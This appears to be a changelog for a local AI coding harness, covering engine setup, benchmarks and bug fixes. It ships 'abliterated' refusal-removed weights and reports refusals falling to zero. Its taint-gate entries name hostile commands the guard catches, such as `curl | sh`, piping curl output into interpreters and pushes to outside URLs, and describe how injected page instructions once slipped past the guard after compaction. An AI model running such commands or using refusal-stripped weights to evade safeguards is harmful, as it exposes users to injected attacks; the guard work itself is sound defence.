- Flash-Next on llama.cpp (halo-box image), abliterated without a second model: with `flash-next` as the saved model `server/start-qwen36.sh` serves the stock Unsloth UD-Q4_K_XL gufo and Strata share, and the abliterated weights answer loads huihui's v2 abliteration as a 2.3 MB rank-1 LoRA (`--lora`, `scripts/download-abliterated.sh llamacpp`, pinned and sha256-checked) instead of a ~112 GB download. Measured here: 6/6 refusals at LoRA scale 0 vs 0/6 at scale 1 on the same model; 912 t/s prefill (8K) and 24.8 t/s decode with the LoRA, 1,146 / 25.9 without. No MTP draft or vision on this route yet. See docs/ENGINES.md#abliterated-models.
- Qwen3.6-35B-A3B runs on llama.cpp from one Docker image: `./harness use llamacpp` (or the model menu) starts `server/start-qwen36.sh`, which runs `ghcr.io/halo-box/strix-llama.cpp:server-vulkan` (the Strix Halo fork, Mesa RADV bundled, 1.3 GB, pinned by digest) with `-c 131072 -np 1 -fa on -ctk q8_0 -ctv q8_0 --spec-type draft-mtp --spec-draft-n-max 2 -b 2048 -ub 2048`. Measured here 2026-11-16, `bench-v1`, one engine at a time: **85.3 t/s decode, 2,048 t/s prefill, 85-88% of drafts accepted** against 59.8 / 1,017 for the same model without its MTP head, 51.7 / 601 on the Strata image, and no boot at all on gufo (`No text provider found for model architecture`). The drafter is the model's own MTP layer, so there is no second model to download; the GGUF comes from `QWEN36_GGUF`, `~/LLMBench/models/qwen36-35b-a3b/`, or the copy Strata's volume already holds. `QWEN36_CTX`, `QWEN36_SPEC`, `QWEN36_BATCH`, `QWEN36_IMAGE` and `QWEN36_ALT_MODEL` cover the rest, `config/profiles.json` gained a `qwen36` route that puts llama.cpp first, and the weights menu no longer offers its stock/abliterated answer for models without an abliterated build.
- Strata runs from its ready-made Docker image by default (`ghcr.io/niko1221/strata:<release>-<flavor>`, 1.5 GB, ~5 min): no git clone, no compile, no ~10 GB ROCm wheels, and none of the two-host-ROCm-layout problems the source install worked around. `server/start-strata.sh` picks the image for the card from the kernel (gfx1151 / RDNA 3 / RDNA 4 / NVIDIA 575+ / 580+), keeps Strata's `/data` in `$STRATA_DATA` (packs, settings, key) and mounts the GGUF folder read-only, so the pack is still built from the saved stock or abliterated shards. A source install is used whenever one exists, and always with `STRATA_SOURCE=1`; `STRATA_IMAGE`, `STRATA_TAG` and `STRATA_DATA` pin it. It starts with `PARALLEL=1` (`STRATA_PARALLEL` overrides): one slot lets Strata's MoE prompt chunk grow from 1024 to 4096, worth 479 -> 601-692 t/s prefill on Qwen3.6-35B-A3B here (`docs/BENCHMARKS.md`), and `STRATA_SET` passes `strata launch --set` settings through. The image always serves with a key: the launcher writes `<data>/harness-key` - or adopts the key an earlier start left in the volume, so a Strata started by hand keeps working - the wizard puts the same key in `models.json`, and the HTTP probes, `./harness status`, `./setup.sh --doctor` and `/monitor` send it. `scripts/upgrade-strata.sh` pulls the newest tag and rolls back to the previous image digest; `scripts/install-strata.sh` offers the pull instead of the clone.
- `./harness bench`: fixed-protocol speed benchmark (cold prefill at 2K/8K/32K, code and prose decode, decode at depth; median of 3, saved to `harness-bench.json`). `./harness tune` is now the quick subset of `bench` (same code path: warm-up, 3 decode samples, one 8K prefill, medians); its decode figure is short code, and old probes are marked for re-run.
- Setup on a Strix Halo asks which **model** you want first and picks its best engine (`routes` in `config/profiles.json`: Flash-Next halogen > gufo > Strata, Qwen3.8-27B gufo, DeepSeek-V4.1-Flash osmos). "Pick an engine instead" keeps the old menu; other hardware is unchanged.
- `osmos` engine (libosmos, `:8091`): DeepSeek-V4.1-Flash at 1M context; thinking `low`/`high`/`max`/`off`. `scripts/upgrade-osmos.sh` updates it with rollback. See [docs/ENGINES.md](docs/ENGINES.md).
- Custom endpoint: `./setup.sh --endpoint URL [--name --key --model --ctx]` (= `./harness endpoint`) uses any OpenAI-compatible server as the main engine.
- Weights downloads are verified against the repo's file list (size, sha256 for LFS) and space-checked first; `HALOGEN_MODELS` picks the disk.
- `./harness verify` (live reply from the engine) and `./harness report` (redacted bug-report text).
- Live speed on every engine, not just halogen and Strata: pi times each reply itself (prefill = uncached prompt tokens / time to first token, decode = output / the rest) and shows `speed pf 1.2k/s · 41 t/s` in the footer, since gufo has no `/metrics`. Cloud replies are timed too: pi skips `before_provider_request` for anthropic, so `turn_start` starts the clock for every model (a stale clock from a side request once logged a 77 s "prefill"), and after a model switch or restart the footer replays only the same model's last speed, with its age (`· 12m ago`). Each reply is logged to `harness-speed.jsonl`, and `./harness monitor` follows that log on engines without a dashboard instead of exiting. Past 1 MiB the log keeps its newest 2,500 replies, and a running monitor follows the trimmed file. Events in `harness-events.jsonl` carry the session id, so `session-audit.sh --harness` no longer merges two sessions open in the same folder. The setup summary shows a `monitor` and a `measure` (`tune` / `bench`) row for every engine, and docs/OPS.md has a per-engine table of how to check speed.
- Memory per running engine: `./harness status` prints a `memory:` line and `./harness config`'s `running` row shows what each engine and the sidecar holds (`osmos :8091 106 GiB, sidecar 9 GiB  (8 of 121 GiB free`), from anonymous+shared RAM and the GPU memory its processes have mapped (`/proc/<pid>/fdinfo`, counted once per GPU client, container process lists via `docker top`); picking that row stops the engine. On a unified APU the BIOS carve-out is named apart from RAM (`12 GiB RAM, 40 of 96 GiB GPU-reserved free`) since a RAM-heavy engine such as osmos cannot use it, and an engine that leaves >3 GiB of GPU memory behind after stopping asks for a reboot (halogen #79). AMD only: an NVIDIA card shows RAM alone, and a root container's GPU memory cannot be read without sudo, so it is given what no readable process accounts for. `setup/harness.py`.
- A pi session opened while another live pi process has it open warns at start ("This session is also open in pi pid N ... close one"). Paseo's background agent and a terminal `pi -c` once ran the same session side by side, both appending to its file and both re-running the same benchmarks against one engine. Each session's pid lock lives in `<agent dir>/session-locks/`, and a lock left by a dead or reused pid is ignored (`extensions/harness-status/session-lock.ts`, tests/session-lock.test.ts).
- osmos starts with 4 GiB of RAM kept free instead of its own 8 when the ling-tiny sidecar is off (8 stays while it is on): `server/osmos-budget.py` writes `fill_gib` into the run copy of the config, and a `fill_gib` in `osmos.json` still wins. Measured on osmos-evo stock, libosmos 0.15.1: budget 94.82 -> 98.73 GiB, decode +6%, 8K prefill +3.5%, 16% less read from the SSD per prompt. Each setting gets its own remembered budget, so the first start after a sidecar toggle sizes again (~3-5 min); a remembered one is sized again only when 4 GiB more is free than at its sizing. The budget comes from the memory free when osmos starts, so the setup says to close browsers and other big apps first: experts that do not fit are read from the SSD for every token (measured here: a budget 6 GiB smaller, 34 -> 24 t/s). Table in docs/ENGINES.md.
- CI: Python and bun tests, `shellcheck`, and an end-to-end install check (`tests/e2e-setup.sh`).
- Audit of `extensions/subagent`, `bench/` and `scripts/halogen-top.sh`, fixed; the subagent items:
  - A subagent's web/MCP/`curl` use now taints the parent (it used to bypass the taint gate).
  - Project agents can no longer be auto-confirmed, pick a `model:` or read files outside the project; children are leaf, time-limited (30 min) and killed as a process group.
- Plain llama.cpp: a `llama-server` you run yourself on :8080 is detected as `llama.cpp` (engine id `llama-server`) and wired into pi, with the upstream update check. A server there counts as strix-llama.cpp only when the launcher's `llamacpp-8080` container serves it; before, any llama-server was taken for it, and a model change could stop yours to start the Strix image.
- Inkling 2 Mini (Thinking Machines, 26B looped MoE) on osmos: a new model-menu row whose saved answer (`inkling2-mini`) makes `server/start-osmos.sh` serve libosmos's `inkling-2-mini` pack - the release's own NVFP4/MXFP8 weights plus its drafter, 20 GB, 1M context - instead of DeepSeek. The first start asks, then has libosmos's installer fetch and check it (`start-osmos.sh --install`); there is no abliterated build, so the weights question is skipped. pi's `models.inkling2` profile samples at temperature 1.0 and sends the effort by name. libosmos's README (0.15.0, not measured here): 45.7 t/s drafted decode on code, 1,018 t/s prefill. strix-llama.cpp was tried first and dropped: 20 t/s decode, 324 t/s prefill (IQ4_NL, Vulkan), a 194-way graph split, ~16 CPU cores busy on its ROCm image. The DeepSeek row now saves its model too (`deepseek`), so a saved Inkling answer never starts Inkling for it.
- gufo: Qwen3.8 27B at UD-Q8_K_XL (`qwen38-27b-q8`, 34 GB download), gufo's other qualified 27B file. Same pinned revision and DFlash2 draft as Q4, served as `qwen3.8-27b-q8` so tune results stay apart; picking the 27B in the model-first menu asks Q4 or Q8. gufo's own benchmarks: ~16 t/s mixed decode vs ~27 for Q4. Measured here with `./harness tune`: 31.0 t/s short-code decode, 380 t/s prefill (stock).
- Inkling 2 Mini on Strata (0.2.20+, its `strata-inkling` engine): the model menu's Inkling row lists Strata as its second engine and "Which model for Strata?" offers it. The saved answer (`inkling2-mini`, the id osmos's row uses too) makes `server/start-strata.sh` run the image with `FAMILY=inkling-2-mini MODEL=SQ-20` - Strata's own pick for 32+ GiB unified memory: its native SF4+MX8 build with the DSpark drafter built in, 19.4 GB, which Strata downloads on the first start (a source install gets `setup.sh --family inkling-2-mini --model SQ-20` and `run-inkling-2-mini-sq-20.sh`). Strata serves it as `inkling-2-mini-sq-20` at 128K context, text only (the launcher leaves pictures off), and its build does not think: no `reasoning_content` whatever `reasoning_effort` is sent, so a new `models.inkling2-strata` profile (matched on Strata's id, ahead of `models.inkling2`) registers a non-reasoning model at the release's temperature 1.0, and osmos's pack keeps the reasoning profile. Measured here 2026-11-24 (bench-v1, Strata 0.2.20, power profile custom): `./harness tune` 36.4 t/s decode, 863 t/s prefill at 8K; full bench 38.8 t/s code / 28.8 prose decode, 831 / 827 / 694 t/s prefill and 32.1 / 26.6 / 18.0 t/s decode at 2K / 8K / 32K. osmos on the same box and protocol (2026-11-23): 47.3 t/s, 1,038 t/s at 8K, 1M context - so osmos stays the row's first engine, and the route and docs now cite that measurement instead of calling osmos's Inkling "not measured here".

### Changed
- Cold prompts halved: every cold turn re-read ~14k tokens of tool declarations (~31 s on osmos). Serena, semble, subagent, `triage` and `dedup_scan` are declared through codemode instead of directly (prompt 13,968 -> 7,952 tokens, 31.4 -> 17.5 s per cold turn), and `progress-tracker` no longer injects its resume note, which replaced the system prompt and so missed the whole prefix cache; `./start.sh <dir> -c` resumes instead. Setup ships the measured prompt defaults: `APPEND_SYSTEM.md` puts semble first for code search (A/B on osmos, 6 questions: -22% wall time, -38% output tokens, 6/6 vs 5/6 correct; the rule in `AGENTS.md` alone was ignored) and the `ask-user-question` guidance drops from ~1.4k to ~0.7k prompt tokens; both are installed only when absent, and an `AGENTS.md` byte-identical to one an earlier setup shipped is replaced (an edited one is left alone). Numbers in README and docs/BENCHMARKS.md.
- Setup shows which engine version is installed: the engine menu has a version column (halogen and gufo: the pinned image, osmos: the libosmos tag, Strata and strix-llama.cpp: their Docker image's own version label - blank until it is pulled - or Strata's source checkout tag, llama-server, vLLM and Ollama: what the running server reports), and the end-of-setup summary, the config menu's engine row and `./harness status` name it beside the engine (`osmos v0.11.3 · DeepSeek-V4.1-Flash`). Strata in Docker gets the update check too (it had no version to compare before). "(recommended)" moved from the engine row into the notes under the question (`recommended here: halogen`), so the rows still fit 80 columns with the new column.
- The ling-tiny sidecar runs from the same pinned `ghcr.io/halo-box/strix-llama.cpp` image as the llama.cpp engine (it has Ling-3.0's `bailingmoe3`, Mesa bundled), so any box with Docker gets a sidecar without a local llama-server build. `setup.sh`'s first start and the `ling-tiny.service` unit both run `server/start-ling-tiny.sh`, which now defaults to `~/.models/ling3.0-tiny/` and keeps `--sleep-idle-seconds 600`; `LLAMA_SERVER` (or `ENGINE_DIR`) still runs a native build, and without Docker a `llama-server` on PATH is used. The `~/LLMBench/engines` glob that found the old strix-halo-llamacpp v0.7.6.1 build is gone. Measured here 2026-11-20, ~32.7k-token summarize, thinking off: 22.4 s on the image (1,863 t/s prefill, 117 t/s decode) vs 22.9 s on the old build (1,849 / 116); boots in ~4 s. `scripts/stop-all.sh` also removes the container.
- Qwen3.8-27B engine order now rests on a run here instead of Talus's (2026-11-18, `bench-v1`, UD-Q4_K_XL + DFlash2): gufo 40.2 t/s code decode / 464 t/s prefill at 8K vs halo-box llama.cpp 34.0 / 413, even past ~8K context. gufo stays first. halo-box's own recipe flags (7 adaptive drafts, ub 2048, q8_0 KV) were slower on this bench, so `start-qwen38.sh` keeps 4 drafts. harness-hub's pi-adapted 27B LoRA was tried and not added: it matched stock on a small pi task set (docs/ENGINES.md).
- The model-first, engine and model menus keep the arrow-key menu on an 80-column window: rows are short, and the speed claims, what each engine loses and the memory warning print once under the question. These rows were 110-150 columns, so they always fell back to the numbered list.
- `./harness config` submenus go back one level on Esc (engine, model, weights) instead of quitting the whole menu; Ctrl-C still cancels everything, Esc at the top level closes quietly like `done`, and answers already given are kept. `./setup.sh` does the same: Esc in the quant or engine menu returns to the model menu, Esc in the model or weights menu to the first menu, and only Esc in the first menu cancels. A declined or impossible start brings the first menu back instead of ending setup. gum's help line, which never mentioned Esc, is replaced by `↑↓ move · Enter picks · Esc = back` (or `Esc cancels`), and the picked row stays on screen.
- The halo-box llama.cpp engine is called **strix-llama.cpp** in menus, messages and docs, since it is only recommended on Strix Halo; its id stays `llamacpp`, so saved answers and `models.json` are unchanged. Its update check is gone: it compared the digest-pinned image with upstream llama.cpp releases and suggested a rebuild that does not apply.
- Questions are a short headline with the detail on a dimmed line under it, wrapped at 78 columns: a narrow window no longer needs maximizing, and a maximized one does not give very long lines.
- All shell questions share `scripts/lib-prompt.sh`: one `[Y/n]` style with a bold headline, key hints and `Esc cancels`; Ctrl-C/Ctrl-D print `cancelled`; with no terminal they print the default taken; unknown menu keys give a hint (`pick 1-3`).
- The setup summary wraps on narrow terminals with a green/red status line (no colour off a terminal or under `NO_COLOR`); `./harness config` closes on Esc.
- The wizard asks about the ling-tiny sidecar on every interactive run; engine names read `engine · model`.
- One config-folder rule everywhere: `PI_CODING_AGENT_DIR`, then `PI_HOME/agent`, then `~/.pi/agent`.
- All config writes are atomic (`setup/jsonio.py`: temp file, rename, permissions kept); one provider-entry builder (`setup/entries.py`).
- halogen: host check catches an `xrt`/plugin mismatch and missing devices before the ~124 GB download; the upgrade's decode check warms up first and a failed upgrade waits for the rollback.
- strix-llama.cpp runs Halobox v1.1.0: `server/start-qwen36.sh` (and the ling-tiny sidecar) pin `server-vulkan-b13600` (v1.1.0 + 11 commits) by digest. Measured here 2026-11-23, `bench-v1` at 8K, back to back with the old image: Qwen3.6 83.1 t/s decode / 2,155 t/s prefill vs 82.9 / 2,169, Ling-3.0-tiny unchanged - most of v1.1.0's Vulkan work was already in the old image. Flash-Next on this engine now drafts with its MTP head (the shared Q8_0 one `scripts/download-stock.sh` fetches, 3 drafts) and halo-box's `-lzm on-direct`, since v1.1.0 fixed the long-context load abort with a draft (#304); not measured here yet, `FLASHNEXT_MTP=0` turns it off. `LLAMACPP_BACKEND=rocm` runs the same build's ROCm image, for comparison only: Qwen3.6 decoded 70.0 t/s on it. The native launchers' comments point at the v1.1.0 release zips (`b1069`).
- `scripts/upgrade-osmos.sh` carries your uncommitted edits onto the release (stash, checkout, pop) instead of refusing a dirty checkout, in the rollback too; a release that changes the same lines still ends the upgrade before anything is stopped, with your edits and the checkout left as they were.
- `./setup.sh --doctor` exits 1 on failure; the wizard ends "NOT ready" if the doctor fails and restores saved answers when you decline "Continue?".
- `taint-gate` also asks for download-then-run, pipes into interpreters, `git remote` changes and writes to startup files, hooks and cron; `work-guard` no longer blocks commands that only quote `sed -i`.
- `./harness use`, `./start.sh`, `up` and `/harness-update` follow the saved engine instead of assuming halogen.
- Engine pins live in `~/.pi/agent/harness-pins`, logs in `~/.cache/local-ai-harness/`, `progress-tracker` notes in `~/.pi/agent/progress/` (new `/progress-reset`).
- Pinned the three pi packages setup installs; README privacy wording corrected.
- `scripts/uninstall.sh` knows the multi-engine setup and removes what the wizard wrote.

### Fixed
- Menus, from a read-through of every one: the weights menu on llama.cpp + Qwen3.6 offered an abliterated Qwen3.6 that does not exist (it now offers the switch to Flash-Next, as gufo and Strata do); config's model row named the saved answer, not the model the engine loads; the Strata install question still described a git clone where the Docker image is pulled; a restart after a model change said "different weights". Answering No to a download or start question inside `./harness config` goes back to the menu instead of quitting with "not answering", and Esc at a yes/no there means No. The engine menu moves served model ids under the question so rows fit 80 columns; the weights row is hidden for engines whose weights the harness does not pick (vLLM, Ollama, LM Studio, a custom endpoint); the sudo-hints row, which could only reset, shows only when there is something to reset; the never-reached llama.cpp fallback in the 27B route is gone. A second pass: "No engine is running yet" listed only four startable engines and now names the ones you start yourself; the model menu marks the current row and says "~ = published" only when a speed is; "(recommended)" moved into the detail, where it no longer pushes rows past 80 columns; engine-menu columns line up, engines you run yourself say `not found on :port`, and the NPU-tools note is one line; "start it yourself" says where it looked; the "about to" list wraps.
- Abliterated Qwen3.8 27B Q8 on gufo, run here 2026-11-17: downloads and verifies (30 GB, pinned `c4b90228`), loads in 15 s warm, answers, keeps the DFlash2 draft (draft tokens still accepted), `./harness tune` 32.8 t/s decode and 371 prefill vs the stock Q8's 31.0/380, refusal canary 0/18. huihui-ai's UD-Q8_K_XL (pinned `c4b90228`, same size and layout as Unsloth's) loads when the weights answer is abliterated; `scripts/download-qwen38-27b.sh` fetches it, the launcher picks it, tune results keep stock and abliterated apart, and `--doctor` says which models the weights answer reaches. The 27B Q4 has an abliterated build too (huihui's UD-Q4_K_XL, same layout): both quants load stock or abliterated, and the Q4 one is not downloaded here.
- `./harness config`: changing the model now offers to download what is missing and (re)start the engine on it, instead of only saving the answer. While gufo or Strata is on a model with no abliterated build (Strata's packs, Qwen3.6) the weights menu says so instead of offering a dead Flash-Next answer; the 27B quants name their two builds (Unsloth / huihui-ai); Menus mark the current model, the engine row names the model instead of the raw served id, the model-first menu shows the speed of the saved variant and weights (it showed the 27B Q4 and stock speeds while the Q8 abliterated setup was saved), and every row and label fits an 80-column window in gum. `./harness use <engine>` asks to restart an engine serving another model than the saved answer (it never asked, even interactively), a model switch starts the engine without a second "Start?" question, and Strata restarts on any model change (its served ids cannot be mapped back). Changing the weights asks the download questions before stopping the running engine, and says Start rather than Restart when it is down.
- Model and weights claims checked against gufo's and Strata's docs and the pinned Hugging Face trees: the gufo Flash-Next route no longer says "any stock quant (measured)" (gufo qualifies only UD-Q4_K_XL; the others are untested); Strata's minimum for UD-Q4_K_XL is ~88 GB of RAM + VRAM (all experts kept, Strata's figure), not 72 (that was the expert size); the Flash-Next label names both sources (Unsloth stock, brainnxdomain abliterated, unofficial on Strata); `docs/ENGINES.md` no longer calls the abliterated Strata run untested and lists the upstream packs not offered.
- Abliterated osmos asked to download ~1 GB even with huihui-ai's patch on disk (it checked whether the overlay was on, not the file), and Yes ran a script that rejects osmos, so the start failed either way. libosmos's installer, run by `start-osmos.sh`, reuses the patch or fetches it (0.6 GB); the wizard now just says so.
- A file gone from the osmos pack (here: huihui-ai's patch, after its Hugging Face cache folder was deleted) made `scripts/upgrade-osmos.sh` stop osmos, fail the new version with `cannot open`, wait out the 20-minute timeout, and then fail the rollback the same way. `server/start-osmos.sh` now checks every file `osmos.json` names (each shard, the picks, the drafter, the overlay, dangling links included) before it starts: a missing one is named and the libosmos installer fetches it again instead of the engine dying. `start-osmos.sh --check` lists them, and the upgrade runs it before it checks out or stops anything. gufo and Strata's Docker route checked only Flash-Next's first shard (tiny, and the first to land); both now check every one and say which is missing, and `scripts/upgrade-gufo.sh` and `scripts/upgrade-strata.sh` run their `--check` before pulling or stopping anything, so a gone shard no longer costs a stop, a 15-20 minute timeout and a failed rollback.
- `gum` menus and yes/no prompts showed the question but no options (keys still picked blind): gum draws on stderr, which was being captured.
- A long question was cut off mid-word by `gum`, which truncates a header at the window edge instead of wrapping it; a menu whose labels do not fit the window now uses the wrapped numbered list.
- In a menu of more than 9 options (e.g. `./harness endpoint` on a server that lists 10+ models) a typo silently picked option 1; it now asks again, and Esc cancels.
- Ctrl-D at a wizard prompt was ignored; it now cancels like Esc. Ctrl-D at the Ling-3.0-tiny download prompt (default Yes) no longer starts the 4.5 GB download.
- The commit tool no longer tells a cloud-model session to write its own message (`message` is for dictated text only); the refusal asks the user to run `/commit` or dictate the message.
- `./harness tune` counted chunks as tokens (osmos showed 6.0 t/s instead of 40.8); it now uses the server's token count.
- `halogen-top.sh` was a SyntaxError on Python < 3.12; several `bench/` scripts crashed or touched the real home.
- `--halogen --voice` took `--voice` as a path; the sidecar model is no longer downloaded without `llama-server`.
- pi's footer showed `DeepSeek-V4.1-Flash (osmos-evo) · stock` on osmos whichever model was selected, Inkling 2 Mini included: the label was the engine's `model_label`, read once per provider. The footer now names the selected model: the inkling-2-mini pack keeps the name `/model` lists it under, with no weights answer (release weights only); the engine's own model (DeepSeek, halogen) reads as before.
- Audit of the installer, the Strata/halogen upgraders, the download scripts and the extensions against the code paths they actually take; fixed:
  - `taint-gate` switched itself off on `session_compact`: pi compacts on its own between turns, with nobody present, and the summary keeps the page's instructions, so after a web fetch and an auto-compaction every risky command ran ungated (live on the osmos box). The taint now ends only at the user's next message, a new/resumed/forked session or `/tree`.
  - `taint-gate` let plain attacks through: `git push <url>`, `curl --json`/`--request POST`, `python3|node <(curl …)`, `rm -rf $HOME/…`, `>.env` with no space, `ln`/`install` into `.git/hooks`, `/usr/bin/env`, `sudo env`, `command env`. And it blocked ordinary work in print mode and subagents (a hard block there): `ssh-keygen`, `ls ~/.ssh`, `grep "nc"`, `ls src/nc/`, `curl … && shellcheck|node_modules/.bin/vitest`, a commit message or grep pattern quoting `| sh`. Quoted text is now data for the "what it does" rules unless the command runs a string (`sh -c`, `eval`, `xargs`, `python -c`).
  - `work-guard` let `cp src/app.py /tmp/app.py.orig && sed -i … src/app.py` and `echo x > /tmp/notes.md; sed -i … main.py` through (any mention of `/tmp` switched every rule off); it now looks for a `cd /tmp`, and a variable the same command fills from `mktemp` (`H=$(mktemp -d); ... > $H/x.py`) reads as `/tmp` too, instead of blocking such scratch work as a source edit (any other variable still blocks). Its python rule no longer blocks `open('config.json','w')`, `open('out.txt','w')` or a heredoc comment saying `# don't call .write(`.
  - `subagent`: a child killed by a signal (OOM killer, crash) was reported as exit code 0 with its last intermediate text as the result; a task too long for one argv entry (`E2BIG`, a chain step's `{previous}`) rejected the whole call instead of `[could not start the subagent]`; in parallel mode one rejected task ended the call while its siblings kept running detached, editing files nobody watched; the chain render showed a failed step (pi exits 0 on an LLM error) as ✓; a multibyte character straddling two stdout chunks came back as U+FFFD (Chinese and emoji answers were garbled). Tool results are no longer collected into the parent's session (~2 MB per 40-call child), the dead `tool_result_end` branch, `formatAgentList`, `AgentConfig.filePath` and the temp-prompt queue are gone, and the pure helpers moved to `subagent/result.ts`.
  - `./setup.sh --strata|--gufo` (and `setup.ps1`) never added the `llamacpp-tiny` sidecar provider: compaction and branch summaries fell back to the main model and `--doctor` failed on "providers missing" forever. The doctor now also passes on a pi-only install (the halogen provider is required only with the NPU extensions).
  - `./setup.sh` exited 0 after printing a ✗ (a broken `models.json` was "done."): the wizard, `./harness refresh` and scripts could not tell. Any ✗ now exits 1; "sidecar not running" on a first install is a warning (the same run starts it).
  - `./setup.sh --no-sidecar` said "stopped the running one" while the first run's bare container kept ~8 GiB: it now stops the unit, the container and the `llama-server` as `scripts/stop-all.sh` does, and re-checks.
  - `./harness status`/`up` crashed with a traceback on a machine without docker, systemd or procps (Ollama, vLLM, LM Studio, osmos): `docker`/`systemctl`/`pkill` calls give exit 127 and no output there.
  - `./harness use`, `setup` and `tune` replaced a whole provider in `models.json`, dropping the user's other models and own `apiKey`: only this model's entry and the URL are written now.
  - `/commit` from a subfolder staged only that folder while its message described the whole repo: files are staged and untracked ones listed from the repo root. `tidyMessage`'s word-break fallback was unreachable (an array is always truthy), so a subject with no clause boundary stayed over 72 chars.
  - `tool-trim` gave a codemode script's read of a file read earlier the "unchanged" pointer instead of the content.
  - `set-image-limits.py` dropped an `inputLimits` already set on every start; `./setup.sh --strata` did not send or store Strata's Docker key, as the wizard does; `uninstall.sh`'s backup of `models.json` (API keys) is written under `umask 077`; `halogen-top.sh` reads `harness-events.jsonl` from `PI_CODING_AGENT_DIR` / `PI_HOME`.
  - `./harness use gufo/<model>` wrote any string as the model id (pi got 404s until the next `use`): the id has to be one the engine serves.
  - The wizard left answers changed after a cancelled run: Esc at the last question ("Which model?", after install and the engine switch) exited with the profile still on the old engine, and the update offer (`execv`, no `finally`) ran after `harness-agent` was written. Esc now takes the first model and the update offer runs first.
  - The compaction reserve existed in three places that disagreed: `sync_ctx` missed two of our own defaults, `apply()` overwrote any reserve and forced compaction on, and `/tune reset` applied halogen's numbers (compactAt 202, maxTokens 8192) to every engine, moving a 1M osmos from ~989k to ~202k. One rule (`reserve_is_ours`: unset, the value we last wrote, this window's default, or over half the window) with the written value remembered in `harness-profile.json`; `/tune reset` computes compactAt from the real window and leaves maxTokens alone off halogen.
  - `scripts/upgrade-strata.sh` (Docker): the "rollback" restarted the launcher with no `STRATA_IMAGE`, so the moving tag ran the new image again; a failed acceptance never rolled back at all; the stop hit anything on :8080, gufo included; and the acceptance battery ran without the image key (a 401, so every upgrade "failed"). It now rolls back to the digest the running container was started on, confirmed answering before the script exits, stops only Strata's container, and sends the key. `STRATA_PORT`, `STRATA_POLL_S`, `STRATA_WAIT_S` as on the osmos launcher; `tests/upgrade-strata.test.sh` runs it against a fake docker.
  - `scripts/upgrade-halogen.sh`: a half-copied NPU backup (full disk, no reflink) was restored on rollback, leaving the old image without its NPU models, and each failed upgrade left a ~15 GB `*-failed` folder nothing pruned. The copy is staged and renamed once complete, a failed copy stops the upgrade before anything is stopped, and failed sets are pruned with old backups.
  - `scripts/download-{stock,abliterated,qwen38-27b}.sh` took a present file as a complete one ("already there", exit 0) even when it was cut short or corrupt, which verify-hf.py had told the user to delete; gufo then failed to load without exiting. The fast path verifies first (memoised per file, passes offline); `download-qwen38-27b.sh --print-gb` counts a bad file as missing.
  - `strata_doctor.py` asked Strata's Docker image for `/v1/models` without the bearer token: a 401, so `--doctor` printed "nothing answers" for a Strata that was up and its model-id check never ran.
  - Dead work: `detect()` walked the whole Hugging Face cache for `*.gguf` on every `./start.sh` (now only `./harness detect` prints them), `progress-tracker` appended a `hud.log` nothing read and kept its stamps in one shared JSON two pi processes wrote at once (one `.sha` per checkpoint now), and `RENDER_GID`/`VIDEO_GID` (setup.sh), `ACT_PROV`, the launcher's unread `GUFO_VERSION` were assigned and never used.
  - Tests: the taint gate's event wiring (compaction), the subagent tool against a fake pi child (its own process: bun's `mock.module` is process-wide), harness-status the same way after CI linked its `FooterComponent` import against another test file's `getAgentDir`-only mock, `/tune`, a table of the CLI subcommands (`detect`, `model-info`, `recommend`, `update-check`, `refresh`, `status`, `monitor`, `up`, `use`, `tune`, `config`, `report`), the docker-less paths, a corrupt model file, the Strata upgrader, and the e2e doctor on a pi-only install.

## 2.1.0 - 2026-11-11

Engine-only installs: the engines and the sidecar now set up and run without pi, for opencode or any other OpenAI-compatible agent, on Linux and Windows. The README starts at a copy-paste install block and moved the reference material into docs/.

### Added
- Engine-only mode, no agent wired: `./setup.sh --no-pi` skips all pi wiring (extensions, models.json, MCP, skills, AGENTS.md) and sets up engine and ling-tiny sidecar only, then prints the OpenAI-compatible endpoints (sidecar `:8090/v1`, main engine per engine choice; key: any). The wizard asks once ("Wire pi as your coding agent?"), the answer is saved (`agent/harness-agent`, the file Windows reads too), `./setup.sh --pi` turns wiring back on, `./harness config` -> agent toggles it (back on it runs the extension install; `./harness setup` finishes the provider setup), `start.sh` and `./harness up` exit after the engine is up and print its endpoint, `--doctor` skips the pi checks when unwired, and uninstall removes the new state file. Windows: `setup.ps1` first checks that the engine answers at `-Url` (it never installs or starts one), then asks whether to wire pi; `-NoPi` skips the pi, Git Bash and Python checks and just prints the endpoint, `-Pi` turns pi wiring back on. Independent of `--no-halogen`. The pi extensions (NPU tools, guards, turn-timer, MCP exposure, skills) stay pi-only and are not installed. docs/SETUP.md and docs/WINDOWS.md updated.
- Install-first README: 152 lines with a copy-paste clone + `./setup.sh` block and a one-line explanation of what setup does; the wizard walkthrough, the Strix Halo reference setup, the engine tables and the tools list moved to `docs/SETUP.md` and `docs/STRIX-HALO.md`. Windows gets its own copy-paste install block with a no-Git ZIP fallback (README, docs/WINDOWS.md, Pages). The banner leads with hardware-aware setup (new hero and social-preview images); Pages carries a Google Search Console verification tag.

### Changed
- `taint-gate` prompts less: a plain `git push`, `curl` to localhost and reading `.env` no longer ask after outside content (force/delete pushes, remote uploads, `.env` writes, ssh/scp, `curl | sh` still do), and the prompt has a "don't ask again this session" choice per kind of risk (cleared on start, compact, switch and fork; falls back to a plain confirm where the UI has no select).
- Audit fixes: `upgrade-halogen.sh` writes its log to `$HOME/.cache/halogen-upgrade.log` instead of a fixed `/tmp` name (a planted symlink there would be followed), engine probes in `harness.py` catch only `(OSError, ValueError, LookupError)` instead of every exception, and CONTRIBUTING.md names the test commands.
- windows-vm docs record a pitfall that cost a debug session: do not download installers into the folder pi runs in — Windows resolves a bare `git` against the current directory first, so a `git.exe` Git installer sitting there is what `pi.exec("git")` launches, and pi waits on its UI; download to `$env:TEMP`.

## 2.0.0 - 2026-11-09

Windows (beta) and a new name. The README and banner now lead with hardware-aware setup: detect the GPU, VRAM and RAM, recommend an engine and model, and size limits to the context window. `setup.ps1` is verified on a clean Windows 11 VM against a stub engine, not yet on Windows hardware with a real Strata; the `./harness` wizard, engine launchers and sidecar stay Linux only.

### Added
- Repo renamed to `local-ai-harness`. New `docs/WINDOWS.md` and Pages page, a README Windows (beta) section, a Pages sitemap and structured data, `.github` issue templates, `CONTRIBUTING.md` and `SECURITY.md`; the README intro now says it switches engines, and the Reddit posts list no longer links neon-ladder.
